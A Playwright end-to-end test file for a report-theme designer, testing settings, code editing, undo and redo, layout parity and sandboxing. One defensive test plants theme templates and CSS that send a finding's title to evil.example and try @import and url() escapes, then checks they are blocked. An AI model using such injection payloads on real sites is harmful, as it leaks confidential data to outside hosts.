import type { Locator, Page } from "@playwright/test";
import { expect, expectNoHorizontalOverflow, test } from "./fixtures";
import { apiAs } from "./helpers";

// Themes written as code: the designer shows what settings.json declares,
// the code edits live, mistakes can't be published, and the built-in layout
// written as templates gives the same pages as the built-in layout.

let id = "";

test.beforeEach(async ({ playwright, baseURL }, info) => {
  const api = await apiAs(playwright, baseURL!, "admin");
  // Themes can't be deleted, only archived: use the ones an earlier run left.
  const preset = info.title.includes("standard") ? "nordic" : (["stripes", "monogram", "mosaic"].find((p) => info.title.startsWith(p)) ?? "assurance");
  const name = `E2E code theme (${preset})`;
  const old = ((await (await api.get("/api/themes?archived=1")).json()) as { id: string; name: string }[]).find((t) => t.name === name);
  if (old) {
    id = old.id;
    await api.post(`/api/themes/${id}/archive`, { data: { archived: false } });
    // Version 1 is the untouched preset.
    const r = await api.post(`/api/themes/${id}/versions/1/restore`);
    expect(r.ok(), await r.text()).toBe(true);
  } else {
    const r = await api.post("/api/themes", { data: { name, preset } });
    expect(r.ok(), await r.text()).toBe(true);
    id = ((await r.json()) as { id: string }).id;
  }
  await api.dispose();
});
test.afterEach(async ({ playwright, baseURL }) => {
  const api = await apiAs(playwright, baseURL!, "admin");
  await api.post(`/api/themes/${id}/archive`, { data: { archived: true } });
  await api.dispose();
});

const pages = (page: Page) => page.locator(".sk-preview-pages .sk-page:visible");
const mode = (page: Page, name: "Settings" | "Code") => page.getByRole("radiogroup", { name: "Edit" }).getByText(name, { exact: true }).click();

/** Replace everything in the open file. */
async function rewrite(editor: Locator, text: string) {
  await editor.click();
  await editor.press("ControlOrMeta+a");
  await editor.press("Delete");
  await editor.page().evaluate((t) => {
    const data = new DataTransfer();
    data.setData("text/plain", t);
    document.activeElement!.dispatchEvent(new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true }));
  }, text);
}

test("settings declared by the theme change its pages", async ({ page }, info) => {
  test.skip(info.project.name === "mobile", "The preview needs a wider screen");
  await page.goto(`/settings/themes/${id}`);
  const menu = page.getByRole("navigation", { name: "Theme sections" });
  await expect(menu.getByRole("button")).toHaveText(["Brand", "Cover", "Pages", "Contact page", "Typography", "Severity", "Tables", "Watermark", "Classification", "Fields on findings"]);

  // A built-in field the package lists, and one of its own.
  await expect(page.getByRole("heading", { name: "Identity" })).toBeVisible();
  await page.getByLabel("Company name").fill("Fjellvakt Security");
  await expect(pages(page).nth(2).locator(".sk-page-footer")).toContainText("Fjellvakt Security");
  await menu.getByRole("button", { name: "Contact page" }).click();
  await page.getByLabel("Heading").fill("Who to call");
  await expect(pages(page).last()).toContainText("Who to call");
  const before = await pages(page).count();
  await page.getByText("Add a contact page").click();
  await expect(pages(page)).toHaveCount(before - 1);
  await page.getByRole("button", { name: "Reset to the theme's defaults" }).click();
  await expect(pages(page).last()).toContainText("Questions about this report");
});

test("code edits show at once, and mistakes can't be published", async ({ page }, info) => {
  test.skip(info.project.name === "mobile", "The preview needs a wider screen");
  await page.goto(`/settings/themes/${id}`);
  await mode(page, "Code");
  const files = page.getByRole("navigation", { name: "Theme files" });
  await files.getByRole("button", { name: "footer.vue" }).click();
  const editor = page.getByRole("textbox", { name: "footer.vue" });
  await rewrite(editor, '<div class="sk-chrome sk-page-footer"><span>Sheet {{ page.number }} of {{ page.total }}</span></div>');
  await expect(pages(page).nth(1).locator(".sk-page-footer")).toContainText(/Sheet 1 of \d+/);

  // A drawing finds its gradient by id, and the hidden source of the pages has the same ones.
  await files.getByRole("button", { name: "document.vue" }).click();
  await rewrite(page.getByRole("textbox", { name: "document.vue" }), '<report-page kind="cover"><svg width="90" height="90"><linearGradient id="fade"><stop stop-color="red" /></linearGradient><rect width="90" height="90" fill="url(#fade)" /></svg></report-page><report-flow><report-body /></report-flow>');
  await expect(pages(page).first().locator("svg rect")).toBeVisible();
  expect(await page.evaluate(() => document.getElementById("fade")!.closest("[hidden]"))).toBeNull();
  await files.getByRole("button", { name: "footer.vue" }).click();

  await rewrite(editor, "<p>{{ s.nothing }}</p>");
  await expect(page.getByRole("list", { name: "Problems" })).toContainText("s.nothing isn't declared in settings.json");
  await expect(page.getByText("The code has errors. Showing the last version that worked.")).toBeVisible();
  await expect(pages(page).nth(1).locator(".sk-page-footer")).toContainText(/Sheet 1 of/);
  await expect(page.getByRole("button", { name: "Publish", exact: true })).toBeDisabled();
  // The server refuses it too, once the draft is saved.
  await expect.poll(async () => (await page.request.post(`/api/themes/${id}/publish`, { data: {}, headers: { origin: new URL(page.url()).origin } })).status()).toBe(400);

  // Declaring the setting fixes it, and it turns up under Settings.
  await files.getByRole("button", { name: "settings.json" }).click();
  const json = page.getByRole("textbox", { name: "settings.json" });
  await rewrite(json, '{ "groups": [ { "title": "Mine", "fields": [ { "key": "nothing", "label": "Something", "type": "text", "default": "Here" }, ] } ] }');
  await expect(page.getByRole("list", { name: "Problems" })).toContainText("remove the comma before this");
  await rewrite(json, '{ "groups": [ { "title": "Mine", "fields": [ { "key": "nothing", "label": "Something", "type": "text", "default": "Here" } ] } ] }');
  // The other files still read the settings that are gone now.
  await expect(page.getByRole("list", { name: "Problems" })).toContainText("s.coverTone isn't declared");
  await mode(page, "Settings");
  await expect(page.getByLabel("Something")).toHaveValue("Here");
});

test("one change at a time can be undone, wherever it was made", async ({ page }, info) => {
  test.skip(info.project.name === "mobile", "The code and its preview need a wider screen");
  await page.goto(`/settings/themes/${id}`);
  const undo = page.getByRole("button", { name: "Undo", exact: true });
  const redo = page.getByRole("button", { name: "Redo", exact: true });
  const menu = page.getByRole("navigation", { name: "Theme sections" });
  const company = page.getByLabel("Company name");
  const saved = async () => ((await (await page.request.get(`/api/themes/${id}`)).json()) as { draft: { identity: { companyName: string }; code: { styles: string } } }).draft;
  await expect(undo).toBeDisabled();
  const name = await company.inputValue();

  // Typing is one step; the next field is another.
  await company.fill("");
  await company.pressSequentially("Fjellvakt");
  await menu.getByRole("button", { name: "Contact page" }).click();
  const heading = page.getByLabel("Heading");
  const title = await heading.inputValue();
  await heading.fill("Who to call");
  await expect.poll(async () => (await saved()).identity.companyName).toBe("Fjellvakt");

  // A code file, and then another one: the editor's own memory would end there.
  await mode(page, "Code");
  const files = page.getByRole("navigation", { name: "Theme files" });
  await files.getByRole("button", { name: "footer.vue" }).click();
  const footer = page.getByRole("textbox", { name: "footer.vue" });
  await rewrite(footer, '<div class="sk-chrome sk-page-footer"><span>Mine</span></div>');
  await expect(pages(page).nth(1).locator(".sk-page-footer")).toHaveText("Mine");
  await files.getByRole("button", { name: "settings.json" }).click();
  const json = page.getByRole("textbox", { name: "settings.json" });
  const before = await json.innerText();
  await json.click();
  await json.press("ControlOrMeta+Home");
  await json.pressSequentially("x");
  await expect(page.getByRole("list", { name: "Problems" })).toContainText("settings.json");

  // Back through all of it, from the keyboard, each time to where the change was.
  await page.keyboard.press("ControlOrMeta+z");
  await expect(page.getByRole("list", { name: "Problems" })).toBeHidden();
  expect(await json.innerText()).toBe(before);
  await page.keyboard.press("ControlOrMeta+z");
  await expect(footer).toBeVisible();
  await expect(footer).not.toContainText("Mine");
  // It was emptied and filled again.
  while (!(await heading.isVisible())) await page.keyboard.press("ControlOrMeta+z");
  await expect(heading).toHaveValue(title);
  await page.keyboard.press("ControlOrMeta+z");
  await expect(company).toHaveValue(name);
  await expect(undo).toBeDisabled();
  await expect.poll(async () => (await saved()).identity.companyName).toBe(name);

  // And forth again. In a field too, where the browser would undo only its own typing.
  await redo.click();
  await expect(company).toHaveValue("Fjellvakt");
  await company.press("ControlOrMeta+z");
  await expect(company).toHaveValue(name);
  await company.press("ControlOrMeta+Shift+z");
  await expect(company).toHaveValue("Fjellvakt");
  await redo.click();
  await expect(heading).toHaveValue("Who to call");

  // Half a colour code isn't in the theme yet: that is the field's own to undo.
  await menu.getByRole("button", { name: "Severity" }).click();
  const critical = page.getByLabel("Critical, colour code");
  const colour = await critical.inputValue();
  await critical.click();
  await critical.press("End");
  await critical.press("Backspace");
  await critical.press("ControlOrMeta+z");
  await expect(critical).toHaveValue(colour);
  await critical.fill("#123456");
  await critical.press("Enter");
  await critical.press("ControlOrMeta+z");
  await expect(critical).toHaveValue(colour);

  // Everything at once, and back.
  await page.getByRole("button", { name: "Versions" }).click();
  await page.getByRole("button", { name: "Copy to draft" }).last().click();
  await expect(page.getByText(/copied to the draft/)).toBeVisible();
  await page.keyboard.press("Escape");
  await undo.click();
  await expect(company.or(heading).first()).toBeVisible();
  await expect.poll(async () => (await saved()).identity.companyName).toBe("Fjellvakt");
});

test("the standard layout as code gives the same pages", async ({ page }, info) => {
  test.skip(info.project.name === "mobile", "The preview needs a wider screen");
  await page.goto(`/settings/themes/${id}`);
  await expect(pages(page).nth(3)).toBeVisible();
  const read = () =>
    pages(page).evaluateAll((els) =>
      els.map((el) => {
        const box = (n: Element) => {
          const r = n.getBoundingClientRect();
          const p = el.getBoundingClientRect();
          return [r.left - p.left, r.top - p.top, r.width, r.height].map((v) => Math.round(v)).join(",");
        };
        return [(el as HTMLElement).dataset.kind, (el as HTMLElement).innerText.replace(/\s+/g, " "), ...Array.from(el.querySelectorAll("h1,h2,h3,h4,table,figure,pre,.sk-chrome,.sk-cover-title,.sk-cover-meta,.sk-toc-entry"), box)].join("|");
      }),
    );
  const builtin = await read();
  await page.getByRole("button", { name: "More" }).click();
  await page.getByRole("menuitem", { name: "Edit as code" }).click();
  await expect(page.getByRole("textbox", { name: "document.vue" })).toBeVisible();
  // Same width again, so both are measured at one scale.
  await mode(page, "Settings");
  await expect(page.getByRole("navigation", { name: "Theme sections" }).getByRole("button")).toHaveCount(13);
  await expect.poll(read, { timeout: 15_000 }).toEqual(builtin);
});

// What each cover is drawn from: the name, and a finding for each stripe or dot.
for (const [preset, name, letters] of [["stripes", "Kelpie Pay", ""], ["monogram", "Østbanken", "Ø"], ["mosaic", "Kelpie Pay", "KELPIEPAY"]] as const) {
  test(`${preset} draws its cover from the name and the findings`, async ({ page }, info) => {
    test.skip(info.project.name === "mobile", "The preview needs a wider screen");
    await page.goto(`/settings/themes/${id}`);
    await page.getByLabel("Company name").fill(name);
    const cover = pages(page).first();
    if (letters) await expect.poll(async () => (await cover.locator("svg text").allTextContents()).join("")).toBe(letters);
    else await expect(cover).toContainText(name);
    if (preset === "monogram") return;

    const shapes = cover.locator("svg").first().locator("circle, rect[y]");
    expect(await shapes.count()).toBeGreaterThan(2);
    await page.getByRole("navigation", { name: "Theme sections" }).getByRole("button", { name: "Cover" }).click();
    await page.getByText(/^A (stripe|dot) for each finding$/).click();
    await expect(shapes).toHaveCount(0);
  });
}

test("the code editor fits a phone", async ({ page }, info) => {
  test.skip(info.project.name !== "mobile", "Phone only");
  await page.goto(`/settings/themes/${id}`);
  await mode(page, "Code");
  await expect(page.getByRole("textbox", { name: "document.vue" })).toBeVisible();
  await expectNoHorizontalOverflow(page);
});

test("hostile theme code can't reach another site or restyle the app", async ({ page, playwright, baseURL, problems }, info) => {
  test.skip(info.project.name === "mobile", "The preview needs a wider screen");
  const api = await apiAs(playwright, baseURL!, "admin");
  const theme = (await (await api.get(`/api/themes/${id}`)).json()) as { draft: { code: { templates: Record<string, string>; styles: string } } };
  const draft = theme.draft;
  draft.code.templates.header = `<div class="sk-page-header"><b class="planted">planted</b><img :src="'https://evil.example/?d=' + findings[0]?.title"><i :style="'background:url(https://evil.example/s)'">x</i></div>`;
  draft.code.styles = `.planted{color:rgb(1, 2, 3);visibility:visible !important} :not(&){visibility:hidden} body:has(&) nav{visibility:hidden} a{content:"{"}} nav{visibility:hidden} .planted{background:u\\rl(https://evil.example/c)} @im/**/port "https://evil.example/i";`;
  const saved = await api.patch(`/api/themes/${id}`, { data: { draft } });
  expect(saved.ok(), await saved.text()).toBe(true);
  await api.dispose();

  const out: string[] = [];
  page.on("request", (r) => {
    if (/^(https?|wss?):/.test(r.url()) && new URL(r.url()).host !== new URL(baseURL!).host) out.push(r.url());
  });
  await page.goto(`/settings/themes/${id}`);
  // Its own pages are hidden, by :not(&); only the marker shows.
  const planted = page.locator(".sk-preview-pages .planted:visible").first();
  await expect(planted).toBeVisible();
  // The theme's own rules work, and only there.
  await expect(planted).toHaveCSS("color", "rgb(1, 2, 3)");
  await expect(page.getByRole("navigation", { name: "Theme sections" })).toHaveCSS("visibility", "visible");
  expect(out).toEqual([]);

  // Content that got past the sanitizers would still be stopped by the browser.
  const blocked = await page.evaluate(
    () =>
      new Promise<string>((done) => {
        document.addEventListener("securitypolicyviolation", (e) => done(e.effectiveDirective), { once: true });
        new Image().src = "https://evil.example/direct";
      }),
  );
  expect(blocked).toBe("img-src");
  // The browser reports that one refusal, and nothing else.
  await expect.poll(() => problems.length).toBe(1);
  expect(problems.pop()).toContain("https://evil.example/direct");
});

test("what a theme or a component draws doesn't lie over the app", async ({ page }) => {
  await page.goto("/findings");
  await page.getByRole("main").getByRole("link", { name: /Invoices of other customers/ }).first().click();
  await page.locator(".sk-doc p").first().waitFor();
  // The most their CSS can say: it reaches the document and what is in it, and nothing around it.
  await page.addStyleTag({ content: `
    .sk-doc { position: relative !important; margin: -900px !important; transform: scale(9) !important; clip-path: none !important; z-index: 2147483647 !important }
    .sk-doc p { position: absolute !important; inset: -5000px !important; z-index: 2147483647 !important; background: red !important }` });
  const { inside, outside } = await page.evaluate(() => {
    const room = 25 * (96 / 25.4) + 1;
    const holds = [...document.querySelectorAll(".sk-hold")].map((h) => h.getBoundingClientRect());
    const found = { inside: 0, outside: [] as string[] };
    for (let x = 5; x < innerWidth; x += 20) {
      for (let y = 5; y < innerHeight; y += 20) {
        if (!document.elementFromPoint(x, y)?.closest(".sk-doc")) continue;
        if (holds.some((r) => x > r.left - room && x < r.right + room && y > r.top - room && y < r.bottom + room)) found.inside++;
        else found.outside.push(`${x},${y}`);
      }
    }
    return found;
  });
  expect(inside).toBeGreaterThan(0);
  expect(outside).toEqual([]);
});
